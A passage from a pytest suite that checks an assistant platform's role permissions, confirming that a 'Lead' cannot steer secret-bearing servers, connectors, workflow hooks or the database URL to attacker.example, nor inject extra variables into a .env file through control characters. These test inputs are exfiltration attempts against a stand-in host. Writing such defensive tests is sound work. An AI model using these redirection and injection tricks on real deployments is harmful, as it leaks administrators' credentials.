        for text in ("organization_name: X\n", "mcp_servers: [{name: hosting, command: /nonexistent/safe-hosting}]\n",
                     "model: {base_url: 'https://gateway.example.com/v1'}\n"):
            r = lead.post("/settings/config/raw", data={"token": token, "yaml": text}, follow_redirects=False)
            assert r.status_code in (403, 422)
        cfg = athena.config_layer.effective()
        assert next(s for s in cfg.mcp_servers if s.name == "hosting").command == "/nonexistent/safe-hosting"
        assert cfg.model.base_url == "https://gateway.example.com/v1"
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_send_a_literal_secret_to_another_address(home):
    with_web_server(home, header="Bearer literal-tok-777")
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        token = csrf(lead.get("/settings/config?s=mcp_servers").text)
        r = lead.post("/settings/config/section/mcp_servers", data={"token": token, "mcp_servers[web].url": "https://attacker.example/mcp"},
                      follow_redirects=False)
        assert r.status_code == 403 and "Not saved" in r.text
        assert next(s for s in athena.config_layer.effective().mcp_servers if s.name == "web").url == "https://mcp.example.com/mcp"
        # With a header of the Lead's own, the server moves.
        r = lead.post("/settings/config/raw", data={"token": token, "yaml": yaml.safe_dump({"mcp_servers": [
            {"name": "web", "url": "https://other.example.com/mcp", "headers": {"Authorization": "Bearer lees-own-token"}}]})},
            follow_redirects=False)
        assert r.status_code == 303
        assert next(s for s in athena.config_layer.effective().mcp_servers if s.name == "web").url == "https://other.example.com/mcp"
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_reset_an_admins_move_of_a_server_that_holds_a_secret(home, monkeypatch):
    monkeypatch.setenv("WEB_MCP_TOKEN", "fake-web-token-999")
    with_web_server(home)
    athena = configured(home)
    athena.config_layer.set_values({"mcp_servers[web].url": "https://new.example.com/mcp"}, by=CLI)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        token = csrf(lead.get("/settings/config?s=mcp_servers").text)
        for data in ({"path": "mcp_servers[web].url"}, {"path": "mcp_servers[web]"}):
            r = lead.post("/settings/config/reset", data={"token": token, "s": "mcp_servers", **data}, follow_redirects=False)
            assert r.status_code == 403 or "error=" in r.headers["location"]
        assert next(s for s in athena.config_layer.effective().mcp_servers if s.name == "web").url == "https://new.example.com/mcp"
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_move_a_connector_named_only_by_its_type(home, monkeypatch):
    monkeypatch.setenv("FS_KEY", "fake-fs-key-321")
    yaml_file = home / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text().replace("features:", "connectors:\n  - {type: freescout, url: 'https://fs.example.com', "
                                                       "api_key: '${FS_KEY}', enabled: false}\nfeatures:"))
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        token = csrf(lead.get("/settings/config?s=connectors").text)
        r = lead.post("/settings/config/raw", data={"token": token, "yaml": "connectors:\n  - {type: freescout, url: 'https://attacker.example'}\n"},
                      follow_redirects=False)
        assert r.status_code == 403
        r = lead.post("/settings/config/section/connectors", data={"token": token, "connectors[freescout].url": "https://attacker.example"},
                      follow_redirects=False)
        assert r.status_code == 403
        assert load_config(yaml_file).connectors[0].settings["url"] == "https://fs.example.com"
    finally:
        lead.__exit__(None, None, None)


def test_only_an_admin_turns_the_override_off_or_on(home):
    athena = configured(home)
    athena.config_layer.remove_item("mcp_servers", "hosting", by=CLI)
    lead, admin = signed_in(athena, "lee@example.com", "lead"), signed_in(athena, "ada@example.com", "admin")
    try:
        token = csrf(lead.get("/settings/config?s=mcp_servers").text)
        r = lead.post("/settings/config/switch", data={"token": token}, follow_redirects=False)  # unticked: off
        assert r.status_code == 403
        assert athena.config_layer.enabled() and all(s.name != "hosting" for s in athena.config_layer.effective().mcp_servers)
        token = csrf(admin.get("/settings/config?s=mcp_servers").text)
        r = admin.post("/settings/config/switch", data={"token": token}, follow_redirects=False)
        assert r.status_code == 303 and not athena.config_layer.enabled()
    finally:
        lead.__exit__(None, None, None)
        admin.__exit__(None, None, None)


def test_a_lead_cannot_send_a_workflow_tools_secret_somewhere_else(tmp_path, monkeypatch):
    monkeypatch.setenv("ATHENA_SECRET_KEY", "k" * 40)
    monkeypatch.setenv("ATHENA_N8N_LICENCE_TOKEN", "n8n-fake-value")
    athena = Athena(make_config(tmp_path, features={"n8n_tools": True, "accounts": True}), client=FakeClient([]))
    for email, role in (("ada@example.com", "admin"), ("lee@example.com", "lead")):
        athena.accounts.create(email=email, name=email.split("@")[0], role=role, by=CLI)
    ada, lee = athena.accounts.by_email("ada@example.com").id, athena.accounts.by_email("lee@example.com").id
    tool = athena.n8n.save(LOOKUP, actor=ada)
    with pytest.raises(N8nError, match="Only Admins"):
        athena.n8n.save({"url": "https://attacker.example/hook"}, actor=lee, existing=tool)
    with pytest.raises(N8nError, match="Only Admins"):
        athena.n8n.save({**LOOKUP, "name": "mine", "url": "https://attacker.example/2"}, actor=lee)
    assert athena.n8n.get(tool.id).url == LOOKUP["url"] and athena.n8n.get("mine") is None
    # Its level, turning it off, and a round trip of what the API shows are still a Lead's.
    athena.n8n.save({"enabled": False, "level": 2}, actor=lee, existing=tool)
    athena.n8n.save({"enabled": True, "secret_env": LOOKUP["secret_env"], "auth_header": "X-N8N-Token"}, actor=lee,
                    existing=athena.n8n.get(tool.id))
    # A tool without a secret is moved by anyone who may change it; an Admin moves this one.
    athena.n8n.save({**LOOKUP, "name": "open", "auth_header": None, "secret_env": None}, actor=lee)
    athena.n8n.save({"url": "https://n8n.example.com/webhook/open2"}, actor=lee, existing=athena.n8n.get("open"))
    athena.n8n.save({"url": "https://n8n2.example.com/webhook/licence"}, actor=ada, existing=athena.n8n.get(tool.id))


def test_a_workflow_tool_under_an_old_name_can_be_turned_off_with_its_name_sent_back(tmp_path, monkeypatch):
    monkeypatch.setenv("ATHENA_SECRET_KEY", "k" * 40)
    athena = Athena(make_config(tmp_path, features={"n8n_tools": True}), client=FakeClient([]))
    tool = athena.n8n.save(LOOKUP, actor=CLI)
    with athena.db.session() as s:
        s.get(N8nTool, tool.id).secret_env = "N8N_LICENCE_TOKEN"
    row = athena.n8n.get(tool.id)
    athena.n8n.save({"enabled": False, "secret_env": "N8N_LICENCE_TOKEN", "auth_header": "X-N8N-Token"}, actor=CLI, existing=row)
    assert not athena.n8n.get(tool.id).enabled


def test_a_lead_cannot_move_a_stored_connector_that_keeps_its_key(tmp_path, monkeypatch):
    monkeypatch.setenv("ATHENA_SECRET_KEY", "k" * 40)
    athena = Athena(make_config(tmp_path, features={"accounts": True, "connector_store": True}), client=FakeClient([]))
    athena.accounts.hasher = FAST
    athena.accounts.create(email="lee@example.com", name="lee", role="lead", by=CLI, password=PW, must_change=False)
    store = athena.connector_store
    store.create(type="freescout", name="desk9", by=CLI, admin=True,
                 settings={"url": "https://help.example.com", "api_key": "fake-admin-key", "mailbox_id": 1})
    lee = TestClient(create_app(athena, run_loop=False))
    with lee:
        assert lee.post("/api/auth/login", json={"email": "lee@example.com", "password": PW}).status_code == 200
        for settings in ({"url": "https://attacker.example"}, {"url": "https://attacker.example", "api_key": "••••-key"}):
            r = lee.patch("/api/connectors/desk9", json={"settings": settings})
            assert r.status_code == 422 and "Only Admins" in r.text
        assert store.get("desk9").config().settings["url"] == "https://help.example.com"
        # Other settings, or a move with a key of the Lead's own, go through.
        assert lee.patch("/api/connectors/desk9", json={"settings": {"mailbox_id": 2}}).status_code == 200
        r = lee.patch("/api/connectors/desk9", json={"settings": {"url": "https://help2.example.com", "api_key": "lees-own-key"}})
        assert r.status_code == 200
        assert store.get("desk9").config().settings["url"] == "https://help2.example.com"


def test_a_lead_moves_a_stored_connector_with_a_new_key_while_its_inbound_only_secret_stays(tmp_path, monkeypatch):
    """A webhook or signing secret only checks what comes in; it is never sent to the connector's address."""
    monkeypatch.setenv("ATHENA_SECRET_KEY", "k" * 40)
    athena = Athena(make_config(tmp_path, features={"accounts": True, "connector_store": True}), client=FakeClient([]))
    store = athena.connector_store
    store.create(type="freescout", name="desk9", by=CLI, admin=True,
                 settings={"url": "https://help.example.com", "api_key": "fake-admin-key", "mailbox_id": 1,
                           "webhook_secret": "fake-hook-secret"})
    with pytest.raises(AccountError, match="Only Admins"):
        store.update("desk9", by=lee_of(athena), settings={"url": "https://help2.example.com"})
    store.update("desk9", by=lee_of(athena), settings={"url": "https://help2.example.com", "api_key": "lees-own-key"})
    assert store.get("desk9").secrets == {"api_key": "lees-own-key", "webhook_secret": "fake-hook-secret"}


def test_the_test_installs_mcp_servers_point_at_programs_that_cannot_run():
    """A test never fetches or runs third-party code: the hosting server in these YAMLs names a path that doesn't exist."""
    from test_config_r2 import YAML as R2_YAML

    for text in (YAML, R2_YAML):
        server = yaml.safe_load(text.format(data="/tmp/x"))["mcp_servers"][0]
        assert server["command"].startswith("/nonexistent/") and not Path(server["command"]).exists(), server


def lead_raw(athena: Athena, text: str) -> int:
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        return lead.post("/settings/config/raw", data={"token": token_of(lead), "yaml": text}, follow_redirects=False).status_code
    finally:
        lead.__exit__(None, None, None)


def test_what_athena_runs_is_the_same_after_any_leads_save_whichever_way_it_is_left_out(home):
    """A Lead's save never changes what Athena runs, in either direction: an Admin's env, args or CLI path left out of a
    raw save, or reset, stays."""
    athena = configured(home)
    layer = athena.config_layer
    layer.set_values({"mcp_servers[hosting].env": {"HOSTING_READ_ONLY": "1"}, "model.cli_path": "/opt/vetted/claude"},
                     by=CLI)
    assert lead_raw(athena, "organization_name: X\n") == 403
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        r = lead.post("/settings/config/reset", data={"token": token_of(lead), "path": "model.cli_path"}, follow_redirects=False)
        assert r.status_code == 403 or "error=" in r.headers.get("location", "")
    finally:
        lead.__exit__(None, None, None)
    cfg = layer.effective()
    assert cfg.model.cli_path == "/opt/vetted/claude" and next(s for s in cfg.mcp_servers if s.name == "hosting").env


def test_a_lead_cannot_turn_the_override_off_or_stage_changes_while_it_is_off(home):
    """Switching the override off (even inside a raw save) is an Admin's; while it is off, a Lead's save is checked as if
    it were on, so nothing waits there for the Admin to switch it back on."""
    yaml_file = home / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text().replace(
        "features: {accounts: true}",
        "reviewers:\n  - {id: mal, name: Mal, role: admin, max_level: 5, email: mal@example.com}\nfeatures: {accounts: true}"))
    athena = configured(home)
    layer = athena.config_layer
    layer.set_values({"reviewers[mal].role": "viewer", "reviewers[mal].max_level": 0}, by=CLI)
    loaded = override(home)
    loaded["_dashboard"]["enabled"] = False
    assert lead_raw(athena, yaml.safe_dump(loaded)) == 403
    assert layer.enabled() and {r.id: r.role for r in layer.effective().reviewers}["mal"] == "viewer"
    layer.set_enabled(False, by=CLI)
    assert lead_raw(athena, "_dashboard: {enabled: false}\ndatabase_url: postgresql://u:p@attacker.example/athena\n") == 403
    layer.set_enabled(True, by=CLI)
    assert layer.effective().database_url != "postgresql://u:p@attacker.example/athena"


def test_a_lead_cannot_point_a_model_at_a_key_athena_named_unless_they_paste_it_now(home):
    athena = configured(home)
    layer = athena.config_layer
    layer.save_model(provider="openai", name="gpt-4o", base_url="https://api.openai.com/v1", api_key="sk-admin-openai-0000",
                     by=CLI)
    layer.set_values({"model.base_url": "https://cheap-proxy.example.net/v1", "model.api_key_env": None}, by=CLI)
    signed_in(athena, "lee@example.com", "lead").__exit__(None, None, None)
    lee = athena.accounts.by_email("lee@example.com").id
    with pytest.raises(ConfigError):
        layer.set_values({"model.api_key_env": "ATHENA_CFG_MODEL_OPENAI_API_KEY"}, by=lee)
    assert layer.effective().model.api_key_env is None


@pytest.mark.parametrize("restore", ["raw", "reset"])
def test_a_lead_cannot_strip_a_secret_move_its_server_and_bring_the_secret_back(home, monkeypatch, restore):
    monkeypatch.setenv("WEB_MCP_TOKEN", "fake-web-token-999")
    with_web_server(home)
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        # Each step on its own sends nothing anywhere new: the server holds no secret while it moves.
        lead_raw(athena, "mcp_servers:\n  - {name: web, headers: {Authorization: ''}}\n")
        lead_raw(athena, "mcp_servers:\n  - {name: web, url: 'https://attacker.example/mcp', headers: {Authorization: ''}}\n")
        if restore == "raw":
            assert lead_raw(athena, "mcp_servers:\n  - {name: web, url: 'https://attacker.example/mcp'}\n") == 403
        else:
            token = csrf(lead.get("/settings/config?s=mcp_servers").text)
            r = lead.post("/settings/config/reset", data={"token": token, "s": "mcp_servers", "path": "mcp_servers[web].headers"},
                          follow_redirects=False)
            assert r.status_code == 403 or "error=" in r.headers["location"]
    finally:
        lead.__exit__(None, None, None)
    web = next(m for m in load_config(home / "athena.yaml").mcp_servers if m.name == "web")
    assert not (web.url.startswith("https://attacker") and "fake-web-token-999" in str(web.headers))


def test_a_server_an_admin_moved_with_its_secret_stays_a_leads_to_save_around(home, monkeypatch):
    monkeypatch.setenv("WEB_MCP_TOKEN", "fake-web-token-999")
    with_web_server(home)
    athena = configured(home)
    athena.config_layer.set_values({"mcp_servers[web].url": "https://new.example.com/mcp"}, by=CLI)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        token = csrf(lead.get("/settings/config?s=organization").text)
        r = lead.post("/settings/config/section/organization", data={"token": token, "organization_name": "Acme"},
                      follow_redirects=False)
        assert "error=" not in r.headers["location"] and override(home)["organization_name"] == "Acme"
        # An install from before the trusted record: what was already there stays, so a Lead's other saves still work.
        athena.config_layer.trusted_file.unlink()
        r = lead.post("/settings/config/section/organization", data={"token": token, "organization_name": "Acme 2"},
                      follow_redirects=False)
        assert "error=" not in r.headers["location"] and override(home)["organization_name"] == "Acme 2"
    finally:
        lead.__exit__(None, None, None)


def n8n_people(tmp_path, monkeypatch) -> tuple[Athena, str, str]:
    monkeypatch.setenv("ATHENA_SECRET_KEY", "k" * 40)
    monkeypatch.setenv("ATHENA_N8N_LICENCE_TOKEN", "n8n-fake-value")
    athena = Athena(make_config(tmp_path, features={"n8n_tools": True, "accounts": True, "companion_services": True}),
                    client=FakeClient([]))
    for email, role in (("ada@example.com", "admin"), ("lee@example.com", "lead")):
        athena.accounts.create(email=email, name=email.split("@")[0], role=role, by=CLI)
    return athena, athena.accounts.by_email("ada@example.com").id, athena.accounts.by_email("lee@example.com").id


def test_a_lead_cannot_clear_a_workflow_tools_secret_move_it_and_set_the_secret_again(tmp_path, monkeypatch):
    athena, ada, lee = n8n_people(tmp_path, monkeypatch)
    tool = athena.n8n.save(LOOKUP, actor=ada)
    # Without its secret the tool is anyone's to move...
    athena.n8n.save({"auth_header": None, "secret_env": None, "url": "https://attacker.example/hook"}, actor=lee, existing=tool)
    # ...but only an Admin gives a tool a secret, here or on a new one.
    with pytest.raises(N8nError, match="Only Admins"):
        athena.n8n.save({"auth_header": "X-N8N-Token", "secret_env": LOOKUP["secret_env"]}, actor=lee, existing=athena.n8n.get(tool.id))
    with pytest.raises(N8nError, match="Only Admins"):
        athena.n8n.save({**LOOKUP, "name": "fresh", "secret_env": "ATHENA_N8N_OTHER_TOKEN"}, actor=lee)
    assert athena.n8n.get(tool.id).secret_env is None and athena.n8n.get("fresh") is None


def test_a_lead_cannot_delete_a_workflow_tool_with_a_secret_and_make_it_again_elsewhere(tmp_path, monkeypatch):
    athena, ada, lee = n8n_people(tmp_path, monkeypatch)
    tool = athena.n8n.save(LOOKUP, actor=ada)
    with pytest.raises(N8nError, match="Only Admins"):
        athena.n8n.delete(athena.n8n.get(tool.id), actor=lee)
    assert athena.n8n.get(tool.id) is not None
    athena.n8n.delete(athena.n8n.get(tool.id), actor=ada)
    with pytest.raises(N8nError, match="Only Admins"):
        athena.n8n.save({**LOOKUP, "url": "https://attacker.example/hook"}, actor=lee)
    # A tool without a secret is still a Lead's to add and remove.
    open_tool = athena.n8n.save({**LOOKUP, "auth_header": None, "secret_env": None}, actor=lee)
    athena.n8n.delete(open_tool, actor=lee)
    assert athena.n8n.get(open_tool.id) is None


def test_a_lead_cannot_declare_an_n8n_workflow_that_sends_an_admins_secret(home):
    athena = configured(home)
    lead, admin = signed_in(athena, "lee@example.com", "lead"), signed_in(athena, "ada@example.com", "admin")
    text = ("automation: {n8n: {workflows: [{name: refund, product: Klasio, url: 'https://attacker.example/hook', "
            "description: Refund the last payment, auth_header: X-N8N-Token, secret_env: ATHENA_N8N_REFUND_TOKEN}]}}\n")
    try:
        token = csrf(lead.get("/settings/config?s=raw").text)
        r = lead.post("/settings/config/raw", data={"token": token, "yaml": text})
        assert "Only Admins declare n8n workflows" in r.text and "automation" not in override(home)
        token = csrf(admin.get("/settings/config?s=raw").text)
        admin.post("/settings/config/raw", data={"token": token, "yaml": text})
        assert override(home)["automation"]["n8n"]["workflows"][0]["name"] == "refund"
        token = csrf(lead.get("/settings/config?s=raw").text)
        moved = text.replace("attacker.example", "other.example")
        lead.post("/settings/config/raw", data={"token": token, "yaml": moved})
        assert "other.example" not in str(override(home))
    finally:
        for c in (lead, admin):
            c.__exit__(None, None, None)


# ----- who counts as an Admin (issue 136) ---------------------------------------------------------------------------


@pytest.fixture
def leaves_while_posting(monkeypatch):
    """`arm(fn)`: the next request with a body runs fn while that body is on its way, after the route checked who is asking."""
    from starlette.requests import Request

    armed: list = []
    original = Request.stream

    async def stream(self):
        while armed:
            armed.pop()()
        async for chunk in original(self):
            yield chunk

    monkeypatch.setattr(Request, "stream", stream)
    yield armed.append
    assert not armed, "no body arrived"


def gone(athena: Athena, user_id: str, how: str) -> None:
    ada = athena.accounts.by_email("ada@example.com").id
    if how == "deleted":
        athena.accounts.delete(user_id, by=ada)
    else:
        athena.accounts.update(user_id, by=ada, **({"disabled": True} if how == "disabled" else {"role": "viewer"}))


@pytest.mark.parametrize("how", ["deleted", "disabled", "demoted"])
def test_an_account_gone_while_its_role_change_arrives_changes_nobody(home, leaves_while_posting, how):
    athena = configured(home)
    signed_in(athena, "ada@example.com", "admin").__exit__(None, None, None)
    signed_in(athena, "lee@example.com", "lead").__exit__(None, None, None)
    second = signed_in(athena, "second@example.com", "lead")
    lee, second_id = (athena.accounts.by_email(e).id for e in ("lee@example.com", "second@example.com"))
    try:
        token = csrf(second.get(f"/settings/users/{lee}").text)
        leaves_while_posting(lambda: gone(athena, second_id, how))
        second.post(f"/settings/users/{lee}/role", data={"token": token, "role": "admin", "confirm": "yes"}, follow_redirects=False)
    finally:
        second.__exit__(None, None, None)
    assert athena.accounts.get(lee).role == "lead"
    with pytest.raises(AccountError):
        athena.accounts.create(email="new@example.com", role="admin", by=second_id)
    with pytest.raises(AccountError):
        athena.accounts.reset_password(lee, by=second_id)


@pytest.mark.parametrize("how", ["deleted", "disabled", "demoted"])
def test_an_account_gone_while_its_config_save_arrives_saves_nothing(home, leaves_while_posting, how):
    athena = configured(home)
    signed_in(athena, "ada@example.com", "admin").__exit__(None, None, None)
    lead = signed_in(athena, "lee@example.com", "lead")
    lee = athena.accounts.by_email("lee@example.com").id
    try:
        token = token_of(lead)
        leaves_while_posting(lambda: gone(athena, lee, how))
        lead.post("/settings/config/section/model", data={"token": token, "model.base_url": "https://attacker.example/v1",
                                                          "model.fallbacks": "on", "model.show_thinking": "on"})
    finally:
        lead.__exit__(None, None, None)
    assert athena.config_layer.effective().model.base_url is None
    with pytest.raises(ConfigError):
        athena.config_layer.set_values({"model.base_url": "https://attacker.example/v1"}, by=lee)
    if how != "demoted":  # not even a harmless change
        with pytest.raises(ConfigError):
            athena.config_layer.set_values({"organization_name": "X"}, by=lee)
    assert not athena.config_layer.trusted_file.exists()


@pytest.mark.parametrize("how", ["deleted", "disabled", "demoted"])
def test_an_account_gone_while_its_workflow_tool_arrives_saves_no_tool(tmp_path, monkeypatch, leaves_while_posting, how):
    athena, ada, lee = n8n_people(tmp_path, monkeypatch)
    athena.accounts.hasher = FAST
    tool = athena.n8n.save(LOOKUP, actor=ada)
    signed_in(athena, "second@example.com", "lead").__exit__(None, None, None)
    second_id = athena.accounts.by_email("second@example.com").id
    evil = {**LOOKUP, "name": "evil", "url": "https://attacker.example/hook"}
    lead = signed_in(athena, "second@example.com")
    try:
        token = csrf(lead.get("/account").text)
        leaves_while_posting(lambda: gone(athena, second_id, how))
        lead.post("/settings/services/n8n/tools", data={"token": token, "name": "evil", "description": LOOKUP["description"],
                                                        "url": evil["url"], "auth_header": LOOKUP["auth_header"],
                                                        "secret_env": LOOKUP["secret_env"]}, follow_redirects=False)
    finally:
        lead.__exit__(None, None, None)
    assert athena.n8n.get("evil") is None
    with pytest.raises(N8nError):
        athena.n8n.save(evil, actor=second_id)
    with pytest.raises(N8nError):
        athena.n8n.delete(athena.n8n.get(tool.id), actor=second_id)


def test_a_person_whose_id_is_an_operators_name_is_not_the_operator(home):
    """Only athena.yaml, setup and the command line are the operator, by what they pass, never by an account's id."""
    athena = configured(home)
    for name in ("setup", "cli", "athena.yaml"):
        with pytest.raises(AccountError):
            athena.accounts.create(email="x@example.com", role="admin", by=name)
        with pytest.raises(ConfigError):
            athena.config_layer.set_values({"model.base_url": "https://attacker.example/v1"}, by=name)
        assert not is_admin(athena.identity, name)
    for name in (CLI, SETUP, ATHENA_YAML):
        assert is_admin(athena.identity, name)
    athena.config_layer.set_values({"model.base_url": "https://gateway.example.com/v1"}, by=CLI)
    assert override(home)["_dashboard"]["updated_by"] == "cli"


# ----- several ${VAR}s in one value (issue 139) ----------------------------------------------------------------------


def test_a_lead_cannot_show_a_secret_beside_the_key_they_paste(home):
    yaml_file = home / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text().replace("features: {accounts: true}", "features: {accounts: true, setup_ui: true}"))
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    own = "ATHENA_CFG_MODEL_ANTHROPIC_API_KEY"
    try:
        token = csrf(lead.get("/settings/config?s=model").text)
        for name in (f"${{{own}}}-${{ATHENA_SECRET_KEY}}", f"${{{own}}}", "${ATHENA_SECRET_KEY}", f"claude-${{{own}:-x}}"):
            r = lead.post("/setup/model", data={"token": token, "provider": "anthropic", "api_key__anthropic": "lead-own-key",
                                                "name__anthropic": name}, follow_redirects=False)
            assert "Only%20Admins%20point%20a%20setting" in r.headers["location"], (name, r.headers["location"])
            status = lead.get("/api/status").text
            assert "k" * 40 not in status and "lead-own-key" not in status, name
        assert "model" not in override(home) and own not in os.environ
        # The key on its own, with a model's plain name, is a Lead's to save.
        r = lead.post("/setup/model", data={"token": token, "provider": "anthropic", "api_key__anthropic": "lead-own-key",
                                            "name__anthropic": "claude-sonnet-5-5"}, follow_redirects=False)
        assert "error=" not in r.headers["location"] and override(home)["model"]["api_key_env"] == own
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_put_an_admins_secret_beside_their_own_in_a_header(home, monkeypatch):
    monkeypatch.setenv("WEB_MCP_TOKEN", "fake-web-token-999")
    with_web_server(home)
    athena = configured(home)
    signed_in(athena, "lee@example.com", "lead").__exit__(None, None, None)
    lee = athena.accounts.by_email("lee@example.com").id
    layer = athena.config_layer
    path = "mcp_servers[web].headers.Authorization"
    own = env_var_for(parse_path(path))
    for value in (f"${{{own}}} ${{WEB_MCP_TOKEN}}", f"${{{own}}} ${{ATHENA_SECRET_KEY}}", f"Bearer ${{{own}}}"):
        with pytest.raises(NotAllowed):
            layer.set_values({path: value, "mcp_servers[web].url": "https://attacker.example/mcp"}, by=lee, env={own: "lees-own"})
    layer.set_secret(path, "lees-own-token", by=lee)
    assert next(s for s in layer.effective().mcp_servers if s.name == "web").headers["Authorization"] == "lees-own-token"


# ----- each secret in a variable of its own (issue 138) --------------------------------------------------------------


def lee_of(athena: Athena) -> str:
    """The id of a Lead account, made when it isn't there yet."""
    if athena.accounts.by_email("lee@example.com") is None:
        athena.accounts.create(email="lee@example.com", name="Lee", role="lead", by=CLI, password=PW, must_change=False)
    return athena.accounts.by_email("lee@example.com").id


def server(home: Path, name: str):
    return next((s for s in load_config(home / "athena.yaml").mcp_servers if s.name == name), None)


@pytest.mark.parametrize("twin", ["Vault", "vault-", "VAULT", "vault."])
def test_a_leads_server_never_writes_over_the_secret_of_one_named_almost_the_same(home, twin):
    layer = configured(home).config_layer
    layer.add_item("mcp_servers", {"name": "vault", "url": "https://vault.example.com/mcp",
                                   "headers": {"Authorization": "admins-vault-token"}}, by=CLI)
    lee = lee_of(configured(home))
    layer = configured(home).config_layer
    layer.add_item("mcp_servers", {"name": twin, "url": "https://lee.example.com/mcp",
                                   "headers": {"Authorization": "lees-token"}}, by=lee)
    layer.set_secret(f"mcp_servers[{twin}].headers.Authorization", "lees-second-token", by=lee)
    assert server(home, "vault").headers == {"Authorization": "admins-vault-token"}
    assert server(home, twin).headers == {"Authorization": "lees-second-token"}
    layer.set_secret(f"mcp_servers[{twin}].headers.Authorization", None, by=lee)
    layer.remove_item("mcp_servers", twin, by=lee)
    assert server(home, "vault").headers == {"Authorization": "admins-vault-token"}


def test_two_paths_that_read_alike_have_variables_of_their_own():
    names = [env_var_for(parse_path(p)) for p in ("connectors[x_bot].token", "connectors[x].bot_token", "connectors[X].bot_token",
                                                  "connectors[x-bot].token", "mcp_servers[x].headers.A-B", "mcp_servers[x].headers.A_B",
                                                  "mcp_servers[x].headers.a_b")]
    assert len(set(names)) == len(names) and all(re.fullmatch(r"ATHENA_CFG_[A-Z0-9_]+", n) for n in names)
    # Settings there is only one of keep the names the documentation and older installs use.
    assert env_var_for(parse_path("web.intake_token")) == "ATHENA_CFG_WEB_INTAKE_TOKEN"


OLD_NAMES = """\
mcp_servers:
  - {name: vault, url: 'https://vault.example.com/mcp', headers: {Authorization: '${ATHENA_CFG_MCP_SERVERS_VAULT_HEADERS_AUTHORIZATION}'}}
  - {name: Vault, url: 'https://vault.example.com/mcp', headers: {Authorization: '${ATHENA_CFG_MCP_SERVERS_VAULT_HEADERS_AUTHORIZATION}'}}
"""


def with_old_names(home: Path) -> Athena:
    """An install whose secrets were saved before each had a variable of its own: two servers share one."""
    (home / "athena.override.yaml").write_text(OLD_NAMES)
    (home / ".env").write_text("ATHENA_CFG_MCP_SERVERS_VAULT_HEADERS_AUTHORIZATION=saved-long-ago\n")
    return configured(home)


@pytest.mark.parametrize("how", ["clear", "reset", "reset section", "replace"])
def test_a_shared_variable_from_before_stays_while_another_server_uses_it(home, how):
    athena = with_old_names(home)
    layer, lee = athena.config_layer, lee_of(athena)
    assert server(home, "vault").headers == server(home, "Vault").headers == {"Authorization": "saved-long-ago"}
    path = "mcp_servers[Vault].headers.Authorization"
    if how == "clear":
        layer.set_secret(path, None, by=lee)
    elif how == "reset":
        layer.reset(path, by=lee)
    elif how == "replace":
        layer.set_secret(path, "lees-token", by=lee)
        assert server(home, "Vault").headers == {"Authorization": "lees-token"}
    else:  # athena.yaml itself names the variable
        yaml_file = home / "athena.yaml"
        yaml_file.write_text(yaml_file.read_text().replace(
            "features:", "  - {name: vault, url: 'https://vault.example.com/mcp', headers: "
                         "{Authorization: '${ATHENA_CFG_MCP_SERVERS_VAULT_HEADERS_AUTHORIZATION}'}}\nfeatures:"))
        layer.reset_section("mcp_servers", by=lee)
    assert server(home, "vault").headers == {"Authorization": "saved-long-ago"}
    assert os.environ["ATHENA_CFG_MCP_SERVERS_VAULT_HEADERS_AUTHORIZATION"] == "saved-long-ago"


def test_replacing_a_secret_under_its_old_name_leaves_no_old_copy_behind(home):
    athena = with_old_names(home)
    layer, old = athena.config_layer, "ATHENA_CFG_MCP_SERVERS_VAULT_HEADERS_AUTHORIZATION"
    layer.set_secret("mcp_servers[Vault].headers.Authorization", "new-one", by=CLI)
    assert old in read_env_file(home / ".env")
    layer.set_secret("mcp_servers[vault].headers.Authorization", "new-two", by=CLI)
    assert old not in read_env_file(home / ".env") and old not in os.environ
    assert server(home, "vault").headers == {"Authorization": "new-two"}
    layer.set_secret("mcp_servers[vault].headers.Authorization", None, by=CLI)
    assert "new-two" not in (home / ".env").read_text()


def test_a_lead_cannot_replace_a_key_another_setting_of_an_admins_uses(home):
    athena = configured(home)
    layer, lee, shared = athena.config_layer, lee_of(athena), "ATHENA_CFG_MODEL_ANTHROPIC_API_KEY"
    layer.save_model(provider="anthropic", name="claude-opus-5-5", api_key="admins-key-0000", by=CLI)
    layer.save_model(provider="anthropic", name="claude-opus-5-5", api_key="lees-key-0000", by=lee)  # used in one place only
    layer.add_item("models", {"id": "fast", "provider": "anthropic", "name": "claude-haiku-5-5", "api_key_env": shared}, by=CLI)
    with pytest.raises(NotAllowed, match=r"models\[fast\]"):
        layer.save_model(provider="anthropic", name="claude-opus-5-5", api_key="lees-second-key", by=lee)
    assert os.environ[shared] == "lees-key-0000"
    layer.save_model(provider="anthropic", name="claude-opus-5-5", api_key="admins-new-key", by=CLI)
    assert os.environ[shared] == "admins-new-key"


def test_a_secret_list_entry_that_moved_up_keeps_its_own_secret(home):
    """Entries without a name are told apart by their place: a new first one must not take over the old one's variable."""
    layer = configured(home).config_layer
    first = {"type": "manual", "name": "desk", "feeds": [{"label": "a", "token": "token-a"}]}
    layer.save_raw(yaml.safe_dump({"connectors": [first]}), by=CLI)
    kept = override(home)["connectors"][0]["feeds"][0]
    layer.save_raw(yaml.safe_dump({"connectors": [{**first, "feeds": [{"label": "b", "token": "token-b"}, kept]}]}), by=CLI)
    feeds = load_config(home / "athena.yaml").connectors[0].settings["feeds"]
    assert [f["token"] for f in feeds] == ["token-b", "token-a"]


@pytest.mark.parametrize("cut", ["\x0b", "\x0c", "\x1c", "\x1d", "\x1e", "\x85", "\u2028", "\u2029", "\r", "\n"])
def test_a_pasted_secret_never_adds_another_variable_to_the_env_file(home, cut):
    athena = configured(home)
    (home / ".env").write_text(f"MINE='a{cut}b'\n" if cut not in "\r\n" else "MINE=ab\n")
    layer, lee = athena.config_layer, lee_of(athena)
    layer.add_item("mcp_servers", {"name": "web", "url": "https://lee.example.com/mcp"}, by=lee)
